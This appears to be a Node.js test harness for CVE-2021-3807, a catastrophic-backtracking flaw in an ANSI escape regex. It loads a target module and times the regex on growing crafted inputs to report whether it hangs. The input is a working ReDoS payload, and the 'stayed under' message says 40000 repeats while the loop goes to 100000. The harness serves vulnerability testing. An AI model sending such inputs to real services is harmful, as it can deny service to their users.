// CVE-2021-3807: catastrophic backtracking in the ANSI escape regex.
// Grows the input until it either blows the time budget (triggered) or stays flat.
import path from "node:path";
import { pathToFileURL } from "node:url";

const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const mod = await import(pathToFileURL(path.resolve(root, process.env.ATHAR_ENTRY || "index.js")).href);
const factory = mod.default ?? mod;
const re = typeof factory === "function" ? factory() : factory;

const budgetMs = 1500;
let worst = 0;
let at = 0;
let triggered = false;
for (const n of [2000, 8000, 20000, 50000, 100000]) {
  const s = "\u001b[" + ";".repeat(n);
  const t0 = Date.now();
  re.lastIndex = 0;
  re.test(s);
  const dt = Date.now() - t0;
  if (dt > worst) { worst = dt; at = n; }
  if (dt > budgetMs) { triggered = true; break; }
}
process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? `regex took ${worst} ms on ${at} repeats (super-linear)`
    : `regex stayed under ${budgetMs} ms up to 40000 repeats (worst ${worst} ms)`,
  metrics: { worst_ms: worst, repeats: at },
}) + "\n");
